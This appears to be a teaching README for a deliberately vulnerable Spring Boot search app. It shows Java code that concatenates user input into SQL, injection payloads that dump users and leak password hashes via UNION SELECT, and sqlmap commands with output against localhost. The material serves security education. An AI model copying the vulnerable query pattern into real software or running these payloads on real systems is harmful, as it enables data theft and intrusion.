# Example: User Search - SQL Injection Attack

In this example, we implement a simple Spring Boot web application with a
search page that looks up a user by name in an SQLite database. It is the
Spring Boot version of the `flask-search` example.

The SQL query is built using **string concatenation**, which makes the
application vulnerable to SQL injection. This is done on purpose to
demonstrate the attack. Never build SQL queries this way in production code.

## Build and Run

We build and run the application like any Spring Boot application:

```bash
$ mvn spring-boot:run
```

Then we open the search page in a browser:
```
URL: https://localhost:8443/
```

At startup, the SQLite database file `user.db` is created in the working
directory, and the `users` table is filled with two users
(`schema.sql` and `data.sql`).

## Implementation

The `SearchController` passes the entered username to the
`UserRepository`, which builds the SQL query by **concatenating** the user
input:

```Java
    public List<User> findByUsername(String username)
    {
        // VULNERABLE: the SQL query is built by string concatenation,
        // which allows SQL injection. This is done on purpose to
        // demonstrate the attack!
        String sql = "SELECT id, username, email FROM users WHERE username = '"
                + username + "'";
        logger.info(sql);

        return jdbcTemplate.query(sql, (rs, rowNum) ->
                new User(rs.getInt(1), rs.getString(2), rs.getString(3)));
    }
```

In addition, the application shows **error messages** to the user, similar
to Flask's debug mode (`application.properties`):

```properties
server.error.include-message=always
```

When we enter a single quote `'` into the search field, the error page
reveals the database:
```
[SQLITE_ERROR] SQL error or missing database (unrecognized token: "'''")
```

This **information disclosure** helps an attacker (and `sqlmap`) to
identify the database and to adapt the attack. Without these error
messages, `sqlmap` misidentifies the database in this example and finds
fewer injection techniques (in this case, use the option `--dbms=SQLite`).

## Search for a User

When we enter the username `homer` into the search field, the application
runs the following query:
```sql
SELECT id, username, email FROM users WHERE username = 'homer'
```

and displays the matching user:

| id | username | email                         |
|----|----------|-------------------------------|
| 1  | homer    | homer.simpson@springfield.com |

If we search for a username that does not exist (e.g. `moe`), the
application shows the message `User not found`.

Each executed query is written to the log, so we can follow the attack on
the server side.

## SQL Injection Attack

Because the query is built by concatenating the user input, an attacker can
change the meaning of the query.

### Dump all users

When we enter the following text into the search field:
```
' OR '1'='1
```

the resulting query becomes:
```sql
SELECT id, username, email FROM users WHERE username = '' OR '1'='1'
```

The condition `'1'='1'` is always true, so the application returns **all**
users instead of a single one:

| id | username | email                                  |
|----|----------|----------------------------------------|
| 1  | homer    | homer.simpson@springfield.com          |
| 2  | marge    | marge.simpson@springfield.com          |
| 3  | bart     | bart.simpson@springfield.com           |
| 4  | lisa     | lisa.simpson@springfield.com           |
| 5  | maggie   | maggie.simpson@springfield.com         |
| 6  | ned      | ned.flanders@springfield.com           |
| 7  | apu      | apu.nahasapeemapetilon@springfield.com |
| 8  | barney   | barney.gumble@springfield.com          |
| 9  | burns    | montgomery.burns@springfield.com       |
| 10 | smithers | waylon.smithers@springfield.com        |
| 11 | krusty   | herschel.krustofski@springfield.com    |
| 12 | milhouse | milhouse.vanhouten@springfield.com     |

### Leak the password hashes

With a `UNION SELECT` we can read columns that the page was never meant to
show. When we enter:
```
nobody' UNION SELECT id, username, password FROM users --
```

the resulting query becomes:
```sql
SELECT id, username, email FROM users
WHERE username = 'nobody' UNION SELECT id, username, password FROM users --'
```

The first part matches no user, but the injected `UNION SELECT` adds the
`password` column into the result. The password hashes are now displayed in
the `email` column:

| id | username | email                                                            |
|----|----------|------------------------------------------------------------------|
| 1  | homer    | 2aaab795b3836904f82efc6ca2285d927aed75206214e1da383418eb90c9052f |
| 2  | marge    | b4b811fa40505329ae871e52f03527c3720c9af7fb8607819658535c5484c41e |
| 3  | bart     | 9551dadbf76a27457946e70d1aebebe2132f8d3bce6378d216c11853524dd3a6 |
| 4  | lisa     | d84fe7e07bedb227cffff10009151d96fc944f6a1bd37cff60e8e4626a1eb1c3 |
| 5  | maggie   | aae5be5f6474904b686f639e0fcfd2be440121cd889fa381a94b71750758345e |
| 6  | ned      | c2bc07610fb18d0eb3a72f9806258997e3bc1236b6250d2bed5b8844246659af |
| 7  | apu      | 010d93fae88e4eb67933c14c97e91580da04ab297e9f20e19bc798fc5339e2ca |
| 8  | barney   | 26a05370613ccf56c10ddc2439e319dc808aa9cd14ea8e1b64bde0fc602d3c9d |
| 9  | burns    | 4957900f389e6b2e7976fe410015f2d1916c125246bd01c0af6f480b32e6fb93 |
| 10 | smithers | 96874feedc3c209d13d1c2a9f49ce85cff4ce89c8e057c066bbb729be525eeb0 |
| 11 | krusty   | 5a48828e2c529f4b742a2b58e521199604dc82fd8a0cc2c4259855200445e69a |
| 12 | milhouse | 1ee686b3597d39433752e9f7244682f43d2bcf6acaf120b2a59fdee9d91865e8 |

## Attack the Service with SQLMap

We can use `sqlmap` to find out if the service is vulnerable to SQL
injection. Because the search form uses a POST request, we pass the form
data with the `--data` option.

_Example:_ Fingerprint the database
```bash
$ sqlmap -u "https://localhost:8443/" --data="username=homer" --flush-session

sqlmap identified the following injection point(s) with a total of 41 HTTP(s) requests:
---
Parameter: username (POST)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: username=homer' AND 7622=7622 AND 'tXTV'='tXTV

    Type: time-based blind
    Title: SQLite > 2.0 AND time-based blind (heavy query)
    Payload: username=homer' AND 7340=LIKE(CHAR(65,66,67,68,69,70,71),UPPER(HEX(RANDOMBLOB(500000000/2)))) AND 'jfVP'='jfVP

    Type: UNION query
    Title: Generic UNION query (NULL) - 3 columns
    Payload: username=homer' UNION ALL SELECT NULL,...,NULL-- eiVU
---
[INFO] the back-end DBMS is SQLite
back-end DBMS: SQLite
```

_Example:_ List the tables
```bash
$ sqlmap -u "https://localhost:8443/" --data="username=homer" --tables

[2 tables]
+-----------------+
| sqlite_sequence |
| users           |
+-----------------+
```

_Example:_ Extract the database content
```bash
$ sqlmap -u "https://localhost:8443/" --data="username=homer" --dump -T users

Table: users
[12 entries]
+----+----------------------------------------+------------------------------------------------------------------+----------+
| id | email                                  | password                                                         | username |
+----+----------------------------------------+------------------------------------------------------------------+----------+
| 1  | homer.simpson@springfield.com          | 2aaab795b3836904f82efc6ca2285d927aed75206214e1da383418eb90c9052f | homer    |
| 2  | marge.simpson@springfield.com          | b4b811fa40505329ae871e52f03527c3720c9af7fb8607819658535c5484c41e | marge    |
| 3  | bart.simpson@springfield.com           | 9551dadbf76a27457946e70d1aebebe2132f8d3bce6378d216c11853524dd3a6 | bart     |
| 4  | lisa.simpson@springfield.com           | d84fe7e07bedb227cffff10009151d96fc944f6a1bd37cff60e8e4626a1eb1c3 | lisa     |
| 5  | maggie.simpson@springfield.com         | aae5be5f6474904b686f639e0fcfd2be440121cd889fa381a94b71750758345e | maggie   |
| 6  | ned.flanders@springfield.com           | c2bc07610fb18d0eb3a72f9806258997e3bc1236b6250d2bed5b8844246659af | ned      |
| 7  | apu.nahasapeemapetilon@springfield.com | 010d93fae88e4eb67933c14c97e91580da04ab297e9f20e19bc798fc5339e2ca | apu      |
| 8  | barney.gumble@springfield.com          | 26a05370613ccf56c10ddc2439e319dc808aa9cd14ea8e1b64bde0fc602d3c9d | barney   |
| 9  | montgomery.burns@springfield.com       | 4957900f389e6b2e7976fe410015f2d1916c125246bd01c0af6f480b32e6fb93 | burns    |
| 10 | waylon.smithers@springfield.com        | 96874feedc3c209d13d1c2a9f49ce85cff4ce89c8e057c066bbb729be525eeb0 | smithers |
| 11 | herschel.krustofski@springfield.com    | 5a48828e2c529f4b742a2b58e521199604dc82fd8a0cc2c4259855200445e69a | krusty   |
| 12 | milhouse.vanhouten@springfield.com     | 1ee686b3597d39433752e9f7244682f43d2bcf6acaf120b2a59fdee9d91865e8 | milhouse |
+----+----------------------------------------+------------------------------------------------------------------+----------+
```

**Note**: `sqlmap` caches its results in a session file per host
(`~/.local/share/sqlmap/output/localhost/session.sqlite`). If the database
content has changed since an earlier run (e.g. new users), `sqlmap` shows
the old results. The option `--flush-session` clears the cache for this
target:
```bash
$ sqlmap -u "https://localhost:8443/" --data="username=homer" --dump -T users --flush-session
```

*Egon Teiniker, 2020-2026, GPL v3.0*